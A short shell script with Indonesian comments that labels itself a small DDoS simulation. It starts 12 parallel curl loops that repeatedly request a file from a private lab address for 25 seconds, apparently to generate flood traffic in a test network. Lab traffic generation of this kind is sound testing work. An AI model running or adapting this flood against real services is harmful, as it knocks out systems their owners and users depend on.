#!/bin/sh
# Banjir HTTP: banyak permintaan paralel dalam waktu singkat (simulasi DDoS kecil).
T=172.30.0.10
DUR=${DUR:-25}
echo "http flood mulai $(date +%T), durasi ${DUR}s"
END=$(( $(date +%s) + DUR ))
i=0
while [ $i -lt 12 ]; do
  ( while [ $(date +%s) -lt $END ]; do curl -s -o /dev/null "http://$T/f8.bin"; done ) &
  i=$(( i + 1 ))
done
wait
echo "http flood selesai $(date +%T)"
